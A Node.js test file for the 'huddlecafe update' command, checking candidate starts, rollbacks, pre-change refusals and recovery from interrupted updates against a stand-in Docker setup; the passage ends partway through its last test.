import assert from "node:assert/strict";
import Database from "better-sqlite3";
import { spawnSync } from "node:child_process";
import { createHash, createHmac } from "node:crypto";
import { closeSync, existsSync, mkdirSync, mkdtempSync, openSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { test } from "node:test";
import { readJournal, recordStep } from "../scripts/cli/journal.mjs";
import { main } from "../scripts/cli/main.mjs";
import { newOpId } from "../scripts/cli/ops.mjs";
import { createPrompter } from "../scripts/cli/prompt.mjs";
import { CLEAN_DATA, livekitToken, parseSums, ROLLBACK_DATA } from "../scripts/cli/update.mjs";
import { excluded, snapshot } from "../scripts/snapshot.mjs";

// `huddlecafe update` against a stand-in docker whose data volume is a temporary
// directory: the real snapshot, tar, rollback and cleanup scripts run on it. The
// stand-in tracks which release the app runs (and whether as a candidate), so the
// health, gate and LiveKit probes answer as the real stack would. The release
// downloads, Compose, Caddy and LiveKit are stand-ins.

const root = process.cwd();
const sha = (data) => createHash("sha256").update(data).digest("hex");
const OLD = "1111111111111111111111111111111111111111";
const NEW = "2222222222222222222222222222222222222222";
const image = (name, n) => `ghcr.io/metadot/${name}@sha256:${String(n).repeat(64)}`;
const COMMITS = { [image("app", 1)]: OLD, [image("app", 2)]: NEW, [image("app", 3)]: "3333333333333333333333333333333333333333" };
const version = (tag, commit, n) => `tag=${tag}\ncommit=${commit}\n${["app", "cli", "livekit", "caddy", "redis"].map((name) => `${name}_image=${image(name, n)}`).join("\n")}\n`;

/** A published release: its files and SHA256SUMS, as GitHub serves them. */
function release(tag, commit, n, { upgradeFrom = ["0.1"], minShim = null, livekit = "livekit", shim = null, origin = undefined } = {}) {
  const files = {
    "release.json": `${JSON.stringify({ tag, commit, images: Object.fromEntries(["app", "cli", "livekit", "caddy", "redis"].map((name) => [name, image(name, n)])), min_shim: minShim, upgrade_from: upgradeFrom, ...(origin ? { origin } : {}) })}\n`,
    "docker-compose.production.yml": `compose of ${tag}\n`, Caddyfile: `caddy of ${tag}\n`, "livekit.production.yaml": `${livekit} of ${tag}\n`,
    ...(shim ? { huddlecafe: shim } : {}),
  };
  return { tag, files, sums: Object.entries(files).map(([name, body]) => `${sha(body)}  ${name}`).join("\n") };
}

/** An install of v0.2.0 with data; the latest release is v0.2.1 unless `releases` says otherwise. */
function server(t, { releases = [release("v0.2.1", NEW, 2)], bypassReaches = true, candidateHealthy = true, degraded = false, gateHolds = true, livekitOk = true, upFails = null,
  cleanFails = () => false, envCheckFails = false, envCheckStderr = "PROD_ENV_SOMETHING\n", livekitFailsFirst = 0, freeKb = 10_000_000, measureExit = 0, sitesFail = false, conf = "", migrate = true, config = () => '{"services":{}}', leftovers = () => "", rmFails = false } = {}) {
  const base = mkdtempSync(path.join(tmpdir(), "huddlecafe-update-"));
  t.after(() => rmSync(base, { recursive: true, force: true }));
  const configDir = path.join(base, "etc");
  const installDir = path.join(base, "opt");
  const data = path.join(base, "vol-app");
  const caddy = path.join(base, "vol-caddy");
  for (const dir of [configDir, installDir, data, path.join(data, "uploads"), path.join(caddy, "sites-enabled"), path.join(installDir, "maintenance")]) mkdirSync(dir, { recursive: true });
  writeFileSync(path.join(configDir, "install.conf"), `INSTALL_DIR=${installDir}\nPUBLIC_IP=203.0.113.7\n${conf}`);
  const current = release("v0.2.0", OLD, 1);
  for (const name of ["docker-compose.production.yml", "Caddyfile", "livekit.production.yaml", "release.json"]) writeFileSync(path.join(installDir, name), current.files[name]);
  writeFileSync(path.join(installDir, "VERSION"), version("v0.2.0", OLD, 1));
  writeFileSync(path.join(installDir, ".env.production"), "APP_DOMAIN=office.example.com\nLIVEKIT_DOMAIN=livekit.office.example.com\nLIVEKIT_API_KEY=key1\nLIVEKIT_API_SECRET=a-livekit-secret-of-length\n");
  const db = new Database(path.join(data, "huddlecafe.db"));
  db.exec("CREATE TABLE users (email TEXT)");
  db.prepare("INSERT INTO users VALUES (?)").run("ops@example.com");
  db.close();
  writeFileSync(path.join(data, "uploads", "a.png"), "picture a");
  writeFileSync(path.join(caddy, "sites-enabled", "blog.caddy"), "blog { respond ok }\n");
  const served = Object.fromEntries([current, ...releases].map((r) => [r.tag, r]));
  const latest = releases.at(-1)?.tag ?? "v0.2.0";
  // What runs: the app image, and whether as a candidate.
  const state = { app: image("app", 1), candidate: false, running: true, ups: [] };
  const calls = [];
  const run = (program, args, options = {}) => {
    // The leftover check before each start (commands.mjs removeInterruptedRecreates): none here.
    if (args[0] === "ps" && args.includes("{{.ID}} {{.Names}} {{.State}}")) return { status: 0, stdout: leftovers(), stderr: "" };
    if (args[0] === "rm" && rmFails) return { status: 1, stdout: "", stderr: "Error response from daemon: removal of container is already in progress\n" };
    calls.push({ program, args, env: options.env ?? {}, stdinFile: options.stdinFile ?? null });
    const ok = (stdout = "") => ({ status: 0, stdout, stderr: "" });
    const exec = (command, argv, env = {}) => {
      const out = options.stdoutFile ? openSync(options.stdoutFile, "w", 0o600) : null;
      const input = options.stdinFile ? openSync(options.stdinFile, "r") : null;
      try {
        return spawnSync(command, argv, { encoding: "utf8", env: { ...process.env, ...env }, stdio: [input ?? "ignore", out ?? "pipe", "pipe"] });
      } finally {
        if (out !== null) closeSync(out);
        if (input !== null) closeSync(input);
      }
    };
    if (program === "tar") return exec("tar", args);
    if (args[0] === "image" || args[0] === "pull") return ok();
    if (args[0] === "compose") {
      const sub = args.find((arg) => ["config", "ps", "stop", "up", "exec", "run", "logs"].includes(arg));
      if (sub === "config") return ok(config(args, options.env ?? {}));
      if (sub === "ps") return ok(`${JSON.stringify({ Service: "app", State: state.running ? "running" : "exited" })}\n${JSON.stringify({ Service: "caddy", State: "running" })}\n`);
      if (sub === "stop") { state.running = false; return ok(); }
      if (sub === "logs") return ok("");
      if (sub === "up") {
        const env = options.env ?? {};
        const candidate = env.HUDDLECAFE_CANDIDATE === "1";
        state.ups.push({ app: env.HUDDLECAFE_APP_IMAGE, candidate, recreate: args.includes("--force-recreate"), services: args.slice(args.indexOf("up") + 1).filter((arg) => !arg.startsWith("-")) });
        if (upFails && upFails({ candidate, app: env.HUDDLECAFE_APP_IMAGE })) return { status: 1, stdout: "", stderr: "container failed to start\n" };
        state.app = env.HUDDLECAFE_APP_IMAGE;
        state.candidate = candidate;
        state.running = true;
        // A new release's migrations change the database as it starts.
        if (migrate && state.app === image("app", 2)) {
          const live = new Database(path.join(data, "huddlecafe.db"));
          live.exec("CREATE TABLE IF NOT EXISTS migrated (n INTEGER)");
          live.close();
        }
        return ok();
      }
      const rest = args.slice(args.indexOf(sub) + 1).filter((arg) => arg !== "-T");
      let service;
      let argv;
      if (sub === "exec") [service, ...argv] = rest;
      else {
        const entry = rest.indexOf("--entrypoint");
        service = rest.slice(entry + 2).find((arg) => !arg.startsWith("-"));
        argv = [rest[entry + 1], ...rest.slice(rest.indexOf(service) + 1)];
      }
      if (service === "app") {
        if (argv[1] === "scripts/health-detail.mjs") return ok(`${JSON.stringify(degraded && state.app === image("app", 2) ? { status: "degraded", reason: "INSTANCE_SECRET_MISSING" } : { status: "ok" })}\n`);
        // The measurement before the copy, from the same sizes as du, df and stat below.
        // A test sets it failing: 2 is a release from before --measure (usage), 3 a full volume, 1 a failure.
        if (argv[1] === "scripts/snapshot.mjs" && argv.includes("--measure") && measureExit) return { status: measureExit, stdout: "", stderr: measureExit === 2 ? "--stage takes a name starting backup-stage-\n" : "error[SNAPSHOT_FAILED]: the database could not be opened.\n" };
        if (argv[1] === "scripts/snapshot.mjs" && argv.includes("--measure")) return ok(`${JSON.stringify({ data: 2048 * 1024, free: freeKb * 1024, db: readFileSync(path.join(data, "huddlecafe.db")).length })}\n`);
        if (argv[1] === "scripts/snapshot.mjs") return exec(process.execPath, [path.join(root, "scripts/snapshot.mjs"), ...argv.slice(2)], { DATABASE_PATH: path.join(data, "huddlecafe.db") });
        if (argv[0] === "sh" && argv[2].includes("du -sk")) return ok(`2048\n${freeKb}\n${readFileSync(path.join(data, "huddlecafe.db")).length}\n`);
        return exec(argv[0], argv.slice(1).map((arg) => arg.replaceAll("/app/data", data)));
      }
      if (service === "caddy" && sitesFail && argv[2].includes("du -sk")) return { status: 1, stdout: "", stderr: "du: permission denied\n" };
      if (service === "caddy") return exec("sh", ["-c", argv[2].replace("cd /data", `cd ${caddy}`)]);
      throw new Error(`unexpected compose call: ${args.join(" ")}`);
    }
    if (args.includes("scripts/check-production-env.mjs")) return envCheckFails ? { status: 1, stdout: "", stderr: envCheckStderr } : ok();
    // A one-off container on a volume (the rollback and cleanup scripts).
    assert.equal(args[0], "run", args.join(" "));
    const env = {};
    let at = 1;
    while (args[at] !== "--entrypoint") {
      if (args[at] === "-e") { const [name, ...value] = args[at + 1].split("="); env[name] = value.join("="); at += 2; } else at += args[at] === "-v" || args[at] === "-w" ? 2 : 1;
    }
    if (args[at + 4].includes("for pattern in") && cleanFails()) return { status: 1, stdout: "", stderr: "Read-only file system\n" };
    return exec("sh", ["-c", args[at + 4].replaceAll("/app/data", data)], env);
  };
  let now = 0;
  const fetched = [];
  const hooks = {
    now: () => now, sleep: async (ms) => { now += ms; },
    fetchText: async (url) => {
      fetched.push(url);
      const match = url.match(/releases\/(?:download\/(v[\d.]+)|latest\/download)\/(.+)$/);
      const r = served[match[1] ?? latest];
      if (!r) return null;
      return match[2] === "SHA256SUMS" ? r.sums : r.files[match[2]] ?? null;
    },
    probe: async (url, { cookie = null, post = null } = {}) => {
      const commit = COMMITS[state.app];
      const healthy = state.running && (state.app !== image("app", 2) || candidateHealthy);
      if (url.startsWith("http://127.0.0.1:3000")) return healthy ? { ok: true, status: 200, body: { ok: true, commit } } : { error: "ECONNREFUSED" };
      if (post) {
        if (livekitFailsFirst > 0) { livekitFailsFirst -= 1; return { error: "ECONNREFUSED" }; }
        return livekitOk ? { ok: true, status: 200, body: { rooms: [] } } : { error: "HTTP 401", status: 401 };
      }
      const gate = existsSync(path.join(installDir, "maintenance", "active"));
      const bypass = existsSync(path.join(installDir, "maintenance", "bypass")) ? readFileSync(path.join(installDir, "maintenance", "bypass"), "utf8") : null;
      if (gate && gateHolds && !(cookie && cookie === `hc_probe=${bypass}`)) return { ok: false, status: 503, body: { code: "HC_MAINTENANCE" } };
      if (cookie && !bypassReaches) return { error: "HTTP 502", status: 502 };
      return healthy ? { ok: true, status: 200, body: { ok: true, commit } } : { error: "HTTP 502", status: 502 };
    },
  };
  const lines = { err: "" };
  const out = { line: (l) => { lines.err += `${l}\n`; }, error: (code, message, fix) => { lines.err += `error[${code}]: ${message}\n${fix ? `Fix: ${fix}\n` : ""}`; }, mark: { ok: "OK", fail: "FAIL", warn: "WARN" } };
  const update = async (args = [], { prompter = (phase) => createPrompter({ phase, isTTY: false }), between = () => {}, shimEnv = {} } = {}) => {
    const op = newOpId("update");
    const env = { HC_CONFIG_DIR: configDir, HC_SHIM_VERSION: "1", ...shimEnv };
    const stdout = { write: () => {} };
    const planned = await main(["update", ...args, "--phase", "plan", "--op", op], { env, run, out, stdout, hooks, prompter });
    if (planned !== 0) return { exit: planned, op };
    between(path.join(configDir, "ops", `${op}.json`));
    return { exit: await main(["update", "--phase", "execute", "--op", op], { env, run, out, stdout, hooks, prompter }), op };
  };
  const users = () => {
    const live = new Database(path.join(data, "huddlecafe.db"), { readonly: true });
    try {
      return { emails: live.prepare("SELECT email FROM users").all().map((row) => row.email), migrated: Boolean(live.prepare("SELECT 1 FROM sqlite_master WHERE name = 'migrated'").get()) };
    } finally {
      live.close();
    }
  };
  return { base, configDir, installDir, data, caddy, calls, lines, state, update, users, fetched };
}

const backups = (s) => (existsSync(path.join(s.installDir, "backups")) ? readdirSync(path.join(s.installDir, "backups")) : []);
/** The install as v0.2.0 left it: files, VERSION, data, no page, no journal, nothing aside. */
const onOld = (s, label) => {
  assert.equal(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), version("v0.2.0", OLD, 1), `${label}: VERSION`);
  assert.equal(readFileSync(path.join(s.installDir, "Caddyfile"), "utf8"), "caddy of v0.2.0\n", `${label}: files`);
  assert.deepEqual(s.users(), { emails: ["ops@example.com"], migrated: false }, `${label}: data`);
  assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")) && !existsSync(path.join(s.installDir, "maintenance", "bypass")), `${label}: no page`);
  assert.equal(readJournal(s.configDir), null, `${label}: journal`);
  assert.deepEqual(readdirSync(s.installDir).filter((name) => /^(pre-update-|\.update-)/.test(name)), [], `${label}: nothing aside`);
  assert.deepEqual(readdirSync(s.data).filter((name) => name.startsWith("backup-stage-")), [], `${label}: no snapshot left`);
};

// Value: protects=an update gates the app host, stops the app, snapshots the data and keeps a pre-update archive,
// writes the new release files, starts the new release as a candidate only, checks it (health, the gate with and
// without the bypass, LiveKit), then commits: VERSION, a normal restart, the page down, the snapshot gone;
// fails_when=a step is skipped or reordered, the candidate flag reaches the final start, VERSION changes before the
// checks, or anything is left behind; why_new=new update command; seam=stand-in docker running the real scripts;
// no_claim=Compose, Caddy and LiveKit themselves
test("an update checks the new release as a candidate, then commits", async (t) => {
  const s = server(t);
  const result = await s.update(["--yes"]);
  assert.equal(result.exit, 0, s.lines.err);
  assert.equal(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), version("v0.2.1", NEW, 2));
  for (const name of ["docker-compose.production.yml", "Caddyfile", "livekit.production.yaml"]) assert.equal(readFileSync(path.join(s.installDir, name), "utf8"), name === "Caddyfile" ? "caddy of v0.2.1\n" : name === "livekit.production.yaml" ? "livekit of v0.2.1\n" : "compose of v0.2.1\n");
  assert.deepEqual(s.state.ups.map((up) => [up.app === image("app", 2), up.candidate, up.recreate, up.services]),
    [[true, true, false, []], [true, true, true, ["caddy", "livekit"]], [true, false, false, []]],
    "a candidate start, Caddy and LiveKit recreated on their new files (found in review), then a normal start");
  assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")) && !existsSync(path.join(s.installDir, "maintenance", "bypass")), "the page is down");
  assert.equal(readJournal(s.configDir), null);
  assert.deepEqual(s.users(), { emails: ["ops@example.com"], migrated: true });
  const [archive] = backups(s);
  assert.match(archive, /^huddlecafe-\d{8}T\d{6}Z-pre-v0\.2\.0\.tar\.gz$/);
  assert.deepEqual(readdirSync(s.data).filter((name) => name.startsWith("backup-stage-")), [], "the snapshot is gone after the commit");
  assert.deepEqual(readdirSync(s.installDir).filter((name) => /^(pre-update-|\.update-)/.test(name)), []);
  assert.match(s.lines.err, /OK Running v0\.2\.1\./);
  // The order of the steps: the gate before the stop, the snapshot before the files, VERSION only at the commit.
  const order = s.calls.map((call) => (call.args.includes("--measure") ? "measure" : call.args.includes("scripts/snapshot.mjs") ? "snapshot" : call.args[0] === "compose" ? call.args.find((arg) => ["stop", "up"].includes(arg)) : null)).filter(Boolean);
  // The archive measures the data volume before its copy (backup's own check).
  // Measured before anything stops (the update's own check), and again by the archive before its copy.
  assert.deepEqual(order, ["measure", "stop", "measure", "snapshot", "up", "up", "up"]);
  const checks = s.calls.filter((call) => call.args.includes("scripts/check-production-env.mjs"));
  assert.equal(checks.length, 1, "the deploy check ran on the new settings before anything stopped");
  assert.equal(checks[0].args[checks[0].args.indexOf("--entrypoint") + 1 + 1], image("app", 2));
  assert.ok(checks[0].args.join(" ").includes("--user 0:0"), "found in review: as root, which owns the mode-600 env file");
  assert.ok(checks[0].args.includes("--network") && checks[0].args[checks[0].args.indexOf("--network") + 1] === "none" && checks[0].args.includes("--read-only"),
    "found in review: the release's image checks the settings with no network");
});

// Value: protects=an update from a release too old to measure (it answers --measure with a usage error) is sized with
// du, df and stat and goes on, its archive checked after the copy; fails_when=such an install can never update again,
// or any other failed measurement falls back too (the refusal table); why_new=found in review (10a); seam=the
// measurement's exit; no_claim=a real older image
test("an update from a release that cannot measure is sized as before and goes on", async (t) => {
  const s = server(t, { measureExit: 2 });
  assert.equal((await s.update(["--yes"])).exit, 0, s.lines.err);
  assert.ok(s.calls.some((call) => call.args.some((arg) => String(arg).includes("du -sk /app/data"))), "sized with du");
  assert.match(s.lines.err, /cannot measure its data before the copy; the room is checked after it/);
  assert.equal(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), version("v0.2.1", NEW, 2));
});

// Value: protects=each check of the candidate (its health, a degraded answer, the gate holding people back, the
// bypass reaching it, LiveKit's API, a failed start) puts v0.2.0 back: the snapshot into the data volume (the
// migrated database kept as failed-<time>.db), the old files, the old images, the page down, exit 10;
// fails_when=a failed candidate is committed, its migrated database stays, or anything of the new release is left;
// why_new=new update command; seam=stand-ins whose answers fail one check each; no_claim=real migrations
test("an update whose candidate fails a check puts the old release back (exit 10)", async (t) => {
  for (const [options, reason] of [[{ candidateHealthy: false }, /did not answer healthy/], [{ degraded: true }, /reports degraded \(INSTANCE_SECRET_MISSING\)/],
    [{ gateHolds: false }, /the updating page did not hold people back/], [{ bypassReaches: false }, /did not answer from the new release through Caddy \(HTTP 502\)/], [{ livekitOk: false }, /did not answer an authenticated request \(HTTP 401\)/],
    [{ upFails: ({ candidate }) => candidate }, /starting the new release failed/]]) {
    const s = server(t, options);
    const result = await s.update(["--yes"]);
    assert.equal(result.exit, 10, `${reason}: ${s.lines.err}`);
    assert.match(s.lines.err, /error\[HC_UPDATE_ROLLED_BACK\]: /);
    assert.match(s.lines.err, reason);
    onOld(s, String(reason));
    if (!options.upFails) {
      assert.match(s.lines.err, /Restored the backup taken at .*; you are on v0\.2\.0\. The failed database is kept as failed-\d{8}T\d{6}Z\.db/);
      const failed = readdirSync(s.data).filter((name) => /^failed-.*\.db$/.test(name));
      assert.equal(failed.length, 1, "the migrated database is kept");
    }
    const last = s.state.ups.at(-1);
    assert.deepEqual([last.app, last.candidate, last.recreate], [image("app", 1), false, true], "the old release, recreated, not a candidate");
    assert.equal(backups(s).length, 1, "the pre-update archive is kept");
  }
});

// Value: protects=every refusal comes before any change (no page, no stop, files and VERSION as they were): the
// latest already running, a downgrade, a span the release does not cover (naming the way up), a newer huddlecafe
// command needed, local edits (unless --replace-local-edits, which keeps a copy), image overrides, too little space,
// a file off its checksum, the deploy check on the new settings, another operation's journal, and no answer on a
// terminal; fails_when=a refusal comes after a change, or a check is skipped; why_new=new update command;
// seam=stand-ins; no_claim=GitHub itself
test("an update refuses before any change", async (t) => {
  const tampered = release("v0.2.1", NEW, 2);
  tampered.files.Caddyfile = "caddy that was changed\n";
  const cases = [
    [{ releases: [release("v0.2.0", OLD, 1)] }, () => {}, [], 0, null, /v0\.2\.0 is the latest release; nothing to update/],
    [{ releases: [release("v0.1.9", OLD, 1)] }, () => {}, ["--to", "v0.1.9"], 3, "HC_UPDATE_DOWNGRADE", /v0\.1\.9 is older than this install \(v0\.2\.0\)/],
    [{ releases: [release("v0.4.0", NEW, 2, { upgradeFrom: ["0.3"] })] }, () => {}, [], 3, "HC_UPDATE_SPAN", /updates only from 0\.3\.x, not from v0\.2\.0\.\nFix: Update to the latest v0\.3\.x first/],
    [{ releases: [release("v0.2.1", NEW, 2, { minShim: 2 })] }, () => {}, [], 3, "HC_UPDATE_RELEASE", /the huddlecafe command of v0\.2\.1 could not be downloaded/],
    [{ releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim: "#!/usr/bin/env bash\nSHIM_VERSION=1\n" })] }, () => {}, [], 3, "HC_UPDATE_SHIM", /needs version 2 of the huddlecafe command, and its own is 1/],
    [{ releases: [release("v0.2.1", NEW, 2, { minShim: "two" })] }, () => {}, [], 3, "HC_UPDATE_SHIM", /needs version two of the huddlecafe command/],
    [{}, (s) => writeFileSync(path.join(s.installDir, "Caddyfile"), "caddy with my change\n"), [], 3, "HC_UPDATE_LOCAL_EDITS", /Caddyfile differs from v0\.2\.0's own/],
    [{ conf: `HUDDLECAFE_APP_IMAGE=${image("app", 3)}\n` }, () => {}, [], 3, "HC_UPDATE_OVERRIDE", /install\.conf names its own images \(HUDDLECAFE_APP_IMAGE\)/],
    [{ freeKb: 1 }, () => {}, [], 3, "HC_UPDATE_NO_SPACE", /an update needs .* MB free in the data volume/],
    // Found in review: the pre-update archive's room counts the Caddy sites (2 MB of data, 3 MB of sites: about 266 MB; 261 without them).
    [{ freeKb: 1 }, (s) => writeFileSync(path.join(s.caddy, "sites-enabled", "big.caddy"), Buffer.alloc(3 * 1024 * 1024, 1)), [], 3, "HC_UPDATE_NO_SPACE", /MB free in the data volume and 26[67] MB in /],
    // Found in review: a measurement that fails refuses (a full volume as no space), never falls back to du.
    [{ measureExit: 3 }, () => {}, [], 3, "HC_UPDATE_NO_SPACE", /the app's data volume is full, so it could not be measured/],
    [{ measureExit: 1 }, () => {}, [], 1, "HC_COMPOSE_FAILED", /the data volume's size could not be read: error\[SNAPSHOT_FAILED\]/],
    [{ sitesFail: true }, () => {}, [], 1, "HC_COMPOSE_FAILED", /the size of the Caddy sites could not be read/],
    [{ releases: [tampered] }, () => {}, [], 3, "HC_UPDATE_RELEASE", /Caddyfile does not match the release's SHA256SUMS/],
    [{ envCheckFails: true }, () => {}, [], 3, "HC_ENV_CHECK", /the deploy check refused the settings with the new release/],
    // Found in review: Caddy's CI setting without the harness stops the update in its plan, before the app is stopped.
    [{ config: () => JSON.stringify({ services: { caddy: { environment: { HUDDLECAFE_CADDY_GLOBAL: "local_certs" } } } }) }, () => {}, [], 3, "HC_TEST_HARNESS", /set HUDDLECAFE_CADDY_GLOBAL, which only the project's CI job uses/],
    [{}, (s) => recordStep(s.configDir, { op: "backup", step: "pack" }), [], 11, "HC_JOURNAL_UNFINISHED", /an earlier backup stopped at step pack/],
    [{}, () => {}, ["--to", "latest"], 2, "HC_USAGE", /--to takes a release tag/],
  ];
  for (const [options, setup, args, exit, code, message] of cases) {
    const s = server(t, options);
    setup(s);
    const caddyfile = readFileSync(path.join(s.installDir, "Caddyfile"), "utf8");
    const result = await s.update(["--yes", ...args]);
    assert.equal(result.exit, exit, `${code}: ${s.lines.err}`);
    if (code) assert.match(s.lines.err, new RegExp(`error\\[${code}\\]: `), code);
    assert.match(s.lines.err, message, code);
    assert.ok(!s.calls.some((call) => call.args[0] === "compose" && call.args.some((arg) => ["stop", "up"].includes(arg))), `${code}: nothing stopped or started`);
    assert.equal(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), version("v0.2.0", OLD, 1), `${code}: VERSION`);
    assert.equal(readFileSync(path.join(s.installDir, "Caddyfile"), "utf8"), caddyfile, `${code}: files`);
    assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")), `${code}: no page`);
    assert.deepEqual(readdirSync(s.installDir).filter((name) => /^(pre-update-|\.update-)/.test(name)), [], `${code}: nothing staged left`);
  }

  // Without a terminal the confirmation is a refusal; on one, the default answer is no.
  const asked = server(t);
  assert.equal((await asked.update([])).exit, 2);
  assert.match(asked.lines.err, /error\[HC_NO_TTY\]/);
  const no = server(t);
  assert.equal((await no.update([], { prompter: (phase) => createPrompter({ phase, isTTY: true, output: { write: () => {} }, read: async () => "" }) })).exit, 2);
  assert.match(no.lines.err, /Update Huddle Cafe v0\.2\.0 → v0\.2\.1:/);
  assert.match(no.lines.err, /stopped before anything was changed/);

  // --replace-local-edits replaces the edit, keeping a copy.
  const edited = server(t);
  writeFileSync(path.join(edited.installDir, "Caddyfile"), "caddy with my change\n");
  assert.equal((await edited.update(["--yes", "--replace-local-edits"])).exit, 0, edited.lines.err);
  assert.equal(readFileSync(path.join(edited.installDir, "Caddyfile"), "utf8"), "caddy of v0.2.1\n");
  const [copy] = readdirSync(edited.installDir).filter((name) => name.startsWith("Caddyfile.local-"));
  assert.equal(readFileSync(path.join(edited.installDir, copy), "utf8"), "caddy with my change\n");
});

// Value: protects=an update stopped part-way is reconciled by the next update: rolled back to the old release when it
// had not committed (the snapshot put back only once it was whole), finished when it had; fails_when=an interrupted
// update leaves the new release half in place, puts back a partial snapshot over the live data, or undoes a
// committed one; why_new=new update command; seam=states built as a crash leaves them; no_claim=a real crash
test("an interrupted update is rolled back by the next one, or finished when it had committed", async (t) => {
  // Stopped while the candidate ran: the snapshot was whole, the files swapped, the database migrated.
  const s = server(t);
  const stamp = "20261125T100000Z";
  const stage = `backup-stage-update-${stamp}`;
  await snapshot({ dataDir: s.data, stage });
  const aside = path.join(s.installDir, `pre-update-${stamp}`);
  mkdirSync(aside);
  for (const name of ["docker-compose.production.yml", "Caddyfile", "livekit.production.yaml", "release.json"]) {
    writeFileSync(path.join(aside, name), readFileSync(path.join(s.installDir, name)));
    writeFileSync(path.join(s.installDir, name), `${name} of v0.2.1\n`);
  }
  const live = new Database(path.join(s.data, "huddlecafe.db"));
  live.exec("CREATE TABLE migrated (n INTEGER)");
  live.close();
  writeFileSync(path.join(s.installDir, "maintenance", "active"), "update\n");
  const record = { op: "update", from: "v0.2.0", to: "v0.2.1", install_dir: s.installDir, aside: `pre-update-${stamp}`, stage, stamp,
    archive: path.join(s.installDir, "backups", `huddlecafe-${stamp}-pre-v0.2.0.tar.gz`), commit_was: OLD };
  recordStep(s.configDir, { ...record, step: "validate", reached: "validate" });
  const result = await s.update(["--yes"]);
  assert.equal(result.exit, 10, s.lines.err);
  assert.match(s.lines.err, /An update to v0\.2\.1 stopped at step validate; this puts v0\.2\.0 back/);
  assert.match(s.lines.err, /The update to v0\.2\.1 stopped part-way/);
  onOld(s, "interrupted");

  // Stopped while copying the data: the partial snapshot is removed, the live data is never replaced by it.
  const early = server(t);
  mkdirSync(path.join(early.data, stage));
  writeFileSync(path.join(early.data, stage, "huddlecafe.db"), "half a copy");
  writeFileSync(path.join(early.installDir, "maintenance", "active"), "update\n");
  recordStep(early.configDir, { ...record, install_dir: early.installDir, aside: `pre-update-${stamp}`, step: "snapshot", reached: "snapshot" });
  assert.equal((await early.update(["--yes"])).exit, 10, early.lines.err);
  assert.match(early.lines.err, /Nothing had changed the data yet; you are on v0\.2\.0/);
  onOld(early, "partial snapshot");

  // Stopped after the commit was recorded, before VERSION was written (found in review): finished from the journal.
  const done = server(t);
  writeFileSync(path.join(done.installDir, "maintenance", "active"), "update\n");
  mkdirSync(path.join(done.data, stage));
  recordStep(done.configDir, { ...record, install_dir: done.installDir, archive: path.join(done.installDir, "backups", "x.tar.gz"), step: "commit", reached: "validate",
    version_text: version("v0.2.1", NEW, 2) });
  mkdirSync(path.join(done.installDir, "backups"));
  assert.equal((await done.update(["--yes"])).exit, 0, done.lines.err);
  assert.match(done.lines.err, /The update to v0\.2\.1 had committed; this finishes it/);
  assert.equal(readFileSync(path.join(done.installDir, "VERSION"), "utf8"), version("v0.2.1", NEW, 2));
  assert.equal(done.state.app, image("app", 2), "started as the new release, never the old images on the new data");
  assert.equal(readJournal(done.configDir), null);
  assert.ok(!existsSync(path.join(done.installDir, "maintenance", "active")));
  assert.ok(!existsSync(path.join(done.data, stage)));
});

// Value: protects=after the commit, a failed restart is reported (exit 6) and never undone: VERSION is the new
// release and the journal is closed; fails_when=a committed update is rolled back or leaves the journal open;
// why_new=spec (after commit, report, never auto-restore); seam=stand-in compose; no_claim=none
test("a failure after the commit is reported, not undone (exit 6), and the next update finishes it", async (t) => {
  let failing = true;
  const s = server(t, { upFails: ({ candidate, app }) => failing && !candidate && app === image("app", 2) });
  const result = await s.update(["--yes"]);
  assert.equal(result.exit, 6, s.lines.err);
  assert.match(s.lines.err, /error\[HC_UPDATE_AFTER_COMMIT\]: v0\.2\.1 passed its checks and is now the install, but restarting it normally failed .* The updating page stays up/);
  assert.equal(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), version("v0.2.1", NEW, 2));
  // Found in review: the candidate may still run (no call-access sweep): the page stays up and the journal open.
  assert.ok(existsSync(path.join(s.installDir, "maintenance", "active")));
  assert.equal(readJournal(s.configDir).step, "commit");
  failing = false;
  assert.equal((await s.update(["--yes"])).exit, 0, s.lines.err);
  assert.match(s.lines.err, /The update to v0\.2\.1 had committed; this finishes it/);
  assert.equal(readJournal(s.configDir), null);
  assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")));
  assert.deepEqual(readdirSync(s.installDir).filter((name) => /^pre-update-/.test(name)), [], "the files kept aside are gone once it finished");
  assert.equal(s.state.candidate, false);
});

// Value: protects=the data rollback replaces only what the snapshot holds (the operator's own files untouched), keeps
// the new release's database as failed-<time>.db, and finishes right when rerun after any interruption, the LiveKit token is a valid HS256 token
// for listing rooms, and SHA256SUMS parses in both formats; fails_when=a second run deletes the restored data or
// renames it as failed, or the token does not verify; why_new=new update command; seam=the real script on a
// directory; no_claim=LiveKit verifying it
test("the data rollback runs twice safely; the LiveKit token and checksums read right", (t) => {
  const fresh = () => {
    const dir = mkdtempSync(path.join(tmpdir(), "huddlecafe-rollback-"));
    t.after(() => rmSync(dir, { recursive: true, force: true }));
    mkdirSync(path.join(dir, "backup-stage-update-x", "uploads"), { recursive: true });
    writeFileSync(path.join(dir, "backup-stage-update-x", "huddlecafe.db"), "the snapshot");
    writeFileSync(path.join(dir, "backup-stage-update-x", "uploads", "a.png"), "a");
    mkdirSync(path.join(dir, "uploads"));
    writeFileSync(path.join(dir, "uploads", "a.png"), "a");
    writeFileSync(path.join(dir, "huddlecafe.db"), "migrated");
    writeFileSync(path.join(dir, "huddlecafe.db-wal"), "wal");
    writeFileSync(path.join(dir, "huddlecafe.db.pre-0042"), "the new release's pre-migration copy");
    // Found in review: what the snapshot leaves out is the operator's, and never touched.
    writeFileSync(path.join(dir, "backup.db"), "the operator's copy");
    mkdirSync(path.join(dir, "restore-staging"));
    writeFileSync(path.join(dir, "restore-staging", "x"), "staging");
    return dir;
  };
  const env = { ...process.env, STAGE: "backup-stage-update-x", STAMP: "S1" };
  const done = (dir, label) => {
    assert.equal(readFileSync(path.join(dir, "huddlecafe.db"), "utf8"), "the snapshot", label);
    assert.equal(readFileSync(path.join(dir, "uploads", "a.png"), "utf8"), "a", label);
